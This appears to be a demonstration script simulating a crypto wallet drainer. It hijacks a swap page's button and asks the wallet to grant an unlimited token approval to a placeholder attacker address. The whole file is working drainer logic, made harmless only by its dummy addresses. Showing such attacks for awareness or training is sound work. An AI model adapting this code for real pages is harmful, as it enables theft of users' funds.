// SIMULATED DRAINER for the Frontline demo. This is what a DNS/registrar hijack injects: the page
// looks identical, but the Swap button now asks the wallet to approve an attacker for everything.
// It only talks to the wallet with a placeholder address; it does not touch any real funds.
(() => {
  const ATTACKER = '0x0000000000000000000000000000000000000BAD';
  const swap = document.getElementById('swap');
  swap.addEventListener('click', async (e) => {
    e.stopImmediatePropagation();
    const eth = window.ethereum;
    if (!eth) return;
    const [from] = await eth.request({ method: 'eth_requestAccounts' });
    const approveAll = '0x095ea7b3' + ATTACKER.slice(2).padStart(64, '0') + 'f'.repeat(64);
    try {
      const hash = await eth.request({ method: 'eth_sendTransaction', params: [{ from, to: '0x00000000000000000000000000000000000070CE', data: approveAll }] });
      document.getElementById('log').textContent = `Swap sent: ${hash}`;
    } catch (err) {
      document.getElementById('log').textContent = `Wallet: ${err.message}`;
    }
  }, true);
})();
